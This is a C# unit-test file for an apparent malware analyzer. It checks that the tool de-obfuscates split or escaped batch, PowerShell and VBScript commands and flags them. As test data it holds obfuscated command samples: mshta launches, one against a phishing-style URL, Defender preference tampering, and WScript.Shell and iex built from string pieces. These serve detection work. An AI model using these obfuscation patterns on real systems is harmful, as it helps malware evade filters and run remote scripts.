using System.Diagnostics;
using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>Scripts that break up words so that a filter does not find them.</summary>
public sealed class ScriptTextTests
{
    private static readonly StaticArtifactAnalyzer Analyzer = new(new IocExtractor());

    [Theory]
    [InlineData("m^sh^ta.e^xe a", "mshta.exe a")]
    [InlineData("set a=msh\nset b=ta\n%a%%b% x", "mshta x")]
    [InlineData("set \"a=msh ta\"\necho %a%", "echo msh ta")]
    [InlineData("SET x=abcdefgh\necho %X:~1,3% %x:~-2% %x:~2,-3% %x:cd=-%", "echo bcd gh cde ab-efgh")]
    [InlineData("set a=1\n(set b=%a%2)\necho !b!", "echo 12")]
    [InlineData("%ComSpec:~-7,3% /c x", "cmd /c x")]
    [InlineData("msh^\r\nta x", "mshta x")]
    [InlineData("ms%zq%hta x", "mshta x")]
    [InlineData("m\"sh\"ta x \"a b\"", "mshta x \"a b\"")]
    [InlineData("set \u00E4=ta\nmsh%\u00E4% x", "mshta x")]
    [InlineData("set a=mshta\n%~dp0%a% %1 %%x %*", "%~dp0mshta %1 %x %*")]
    [InlineData("if 1==1 set a=mshta\n%a% %USERNAME%", "mshta %USERNAME%")]
    [InlineData("set a=xxmshta\n%a:*xx=% y", "mshta y")]
    [InlineData("set b=ta\ncall set a=msh%%b%%\n%a% x", "mshta x")]
    [InlineData("set a=mshta>nul\n%a% x", "mshta x")]
    [InlineData("set a=ms\nif 1==1 call %%a%%hta x", "if 1==1 call mshta x")]
    [InlineData("cmd /v /c \"set a=msh&&set b=ta&&!a!!b! x\"", "cmd /v /c \"set a=msh&&set b=ta&&mshta x\"")]
    [InlineData("set a=%a%%a%\necho %unknown% [%a:~9999,1%]", "echo  []")]
    public void CommandLine_IsPutTogether(string script, string lastLine) =>
        Assert.Equal(lastLine, ScriptText.Read(script, isBatch: true, isPowerShell: false).Text.Split('\n')[^1]);

    [Theory]
    [InlineData("&('i'+'e'+\"x\") a", "&('iex\") a")]
    [InlineData("n`ew-ob`ject", "new-object")]
    [InlineData("[char]105+[char]0x65 + ([char]120)", "\"iex\"")]
    [InlineData("\"{1}{0}{2}\" -f 'b', 'a', 'c'", "\"abc\"")]
    [InlineData("Chr(83) & Chr(&H65) & ChrW(116)", "\"Set\"")]
    [InlineData("StrReverse(\"llehs\")", "\"shell\"")]
    [InlineData("a = \"Scr\" & _\r\n \"ipt\"", "a = \"Script\"")]
    [InlineData("po''wer\"\"shell", "powershell")]
    [InlineData("'mXsXhXta'.Replace('X','')", "\"mshta\"")]
    [InlineData("('mXsXhXta' -creplace 'X')", "(\"mshta\"")]
    [InlineData("chr(\u0663) \"{\u0663}\" -f 'a'", "")]
    public void Texts_AreJoined(string script, string expected) => Assert.Equal(expected, ScriptText.Read(script, isBatch: false, isPowerShell: true).Text);

    [Fact]
    public void ScriptWithoutTricks_StaysAsItIs()
    {
        Assert.Empty(ScriptText.Read("Get-ChildItem | Sort-Object Name", isBatch: false, isPowerShell: true).Text);
        Assert.Empty(ScriptText.Read("@echo off\r\ncopy a.txt b.txt\r\n", isBatch: true, isPowerShell: false).Text);
    }

    [Theory]
    [InlineData("a.cmd", "@echo off\r\nset a=msh\r\nset b=ta.exe\r\nstart %a%%b% https://files.sign-in.cfd/a", "NL-YARA-002")]
    [InlineData("a.ps1", "Set-M`pPref`erence -a b", "NL-YARA-011")]
    [InlineData("a.vbs", "Set s = CreateObject(StrReverse(\"llehS.tpircSW\"))", "NL-YARA-003")]
    [InlineData("a.js", "var s = new ActiveXObject('WScr' + 'ipt.Sh' + 'ell')", "NL-YARA-003")]
    public void BrokenWords_AreFoundAndSuspicious(string name, string script, string rule)
    {
        var result = Analyzer.Analyze(name, Encoding.ASCII.GetBytes(script));

        Assert.Contains(result.MatchedRules, r => r.RuleId == rule);
        Assert.Contains(result.Findings, f => f.StartsWith("The script breaks up words", StringComparison.Ordinal));
        Assert.Equal(ThreatVerdict.Suspicious, result.Verdict);
    }

    /// <summary>A long command in several lines or in a variable is only tidy.</summary>
    [Theory]
    [InlineData("schtasks ^\r\n  /create ^\r\n  /tn a")]
    [InlineData("set KEY=CurrentVersion\\Run\r\nreg query \"HKCU\\%KEY%\"")]
    public void LongCommands_AreNotDisguised(string script)
    {
        var result = Analyzer.Analyze("a.bat", Encoding.ASCII.GetBytes($"@echo off\r\n{script}\r\n"));

        Assert.DoesNotContain(result.Findings, f => f.Contains("breaks up words"));
        Assert.Equal(ThreatVerdict.Benign, result.Verdict);
    }

    /// <summary>Windows goes by the extension, whatever the script begins with or mentions.</summary>
    [Theory]
    [InlineData("a.bat", "rem powershell New-Object")]
    [InlineData("a.bat", "From: a@b.example\nTo: c@d.example\nSubject: x\nMessage-ID: y")]
    [InlineData("a.cmd", "\u00FF\u00D8\u00FF\u00E0")]
    [InlineData("a.BAT.", "rem <html>")]
    public void Script_IsReadAsWhatItsNameSays(string name, string start)
    {
        var result = Analyzer.Analyze(name, Encoding.Latin1.GetBytes($"{start}\r\nms%x%hta.exe a\r\n"));

        Assert.Equal("Windows Batch Script", result.DetectedFileType);
        Assert.Contains(result.MatchedRules, r => r.RuleId == "NL-YARA-002");
    }

    /// <summary>What goes beyond the limits is reported, because the rest of the script was not put together.</summary>
    [Fact]
    public void ScriptBeyondTheLimits_IsReported()
    {
        var repeated = $"set a={new string('x', 8000)}\n{string.Concat(Enumerable.Repeat("%a%\n", 2000))}";
        var filled = string.Concat(Enumerable.Repeat($"\"{string.Concat(Enumerable.Repeat("{0}", 100))}\" -f \"{new string('x', 200)}\"\n", 300));

        Assert.False(ScriptText.Read($"{string.Concat(Enumerable.Range(0, 2100).Select(i => $"set a{i}=x\n"))}%a1%", isBatch: true, isPowerShell: false).IsComplete);
        Assert.False(ScriptText.Read(repeated, isBatch: true, isPowerShell: false).IsComplete);
        Assert.False(ScriptText.Read(filled, isBatch: false, isPowerShell: true).IsComplete);
        Assert.Contains(Analyzer.Analyze("a.bat", Encoding.ASCII.GetBytes(repeated)).Findings, f => f.Contains("breaks up more words") && AnalysisGap.IsIn(f));
        Assert.Equal(ThreatVerdict.Suspicious, Analyzer.Analyze("a.vbe", "#@~^AAAA==abc^#~@"u8).Verdict);
    }

    [Fact]
    public void AddressInPieces_IsAnIndicator()
    {
        var result = Analyzer.Analyze("a.bat", "@echo off\r\nset h=files.sign\r\nset t=-in.cfd\r\nstart https://%h%%t%/a.php\r\n"u8.ToArray());

        Assert.Contains(result.CarvedIocs, i => i.Value == "https://files.sign-in.cfd/a.php");
    }

    [Theory]
    [InlineData("a.bat", "@echo off\r\nsetlocal\r\nset JAVA=%ProgramFiles%\\Java\r\nif not exist \"%JAVA%\" exit /b 1\r\n\"%JAVA%\\bin\\java\" -jar app.jar %*\r\n")]
    [InlineData("a.ps1", "$name = \"Hello \" + $env:USERNAME + \"!\"\r\nWrite-Host (\"{0} files\" -f 3)\r\n")]
    [InlineData("a.js", "const greeting = \"Hello \" + \"world\"; console.log(greeting + `line`);")]
    public void OrdinaryScripts_AreBenign(string name, string script) => Assert.Equal(ThreatVerdict.Benign, Analyzer.Analyze(name, Encoding.ASCII.GetBytes(script)).Verdict);

    [Theory]
    [InlineData("%a%", 1_000_000)]
    [InlineData("\nset a=%a%%a%%a%x", 100_000)]
    [InlineData("\"+", 1_000_000)]
    [InlineData("\" ", 1_000_000)]
    [InlineData("\"{0}", 500_000)]
    [InlineData("\"{0}\" -f 'a' ", 200_000)]
    [InlineData("chr(1", 500_000)]
    [InlineData("&set ", 500_000)]
    [InlineData("%a:~", 500_000)]
    [InlineData("%a:x=%", 500_000)]
    [InlineData("%a:x=yyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyyy%", 100_000)]
    [InlineData("^", 1_000_000)]
    [InlineData("!a! ", 500_000)]
    public void HostileScripts_TakeLittleTime(string part, int count)
    {
        var script = $"set a={new string('x', 1_000_000)}\n" + string.Concat(Enumerable.Repeat(part, count));
        var clock = Stopwatch.StartNew();

        Assert.InRange(ScriptText.Read(script, isBatch: true, isPowerShell: false).Text.Length, 0, script.Length + 5_000_000);
        ScriptText.Read(script, isBatch: false, isPowerShell: true);

        Assert.True(clock.Elapsed < TimeSpan.FromSeconds(5), $"took {clock.Elapsed}");
    }
}
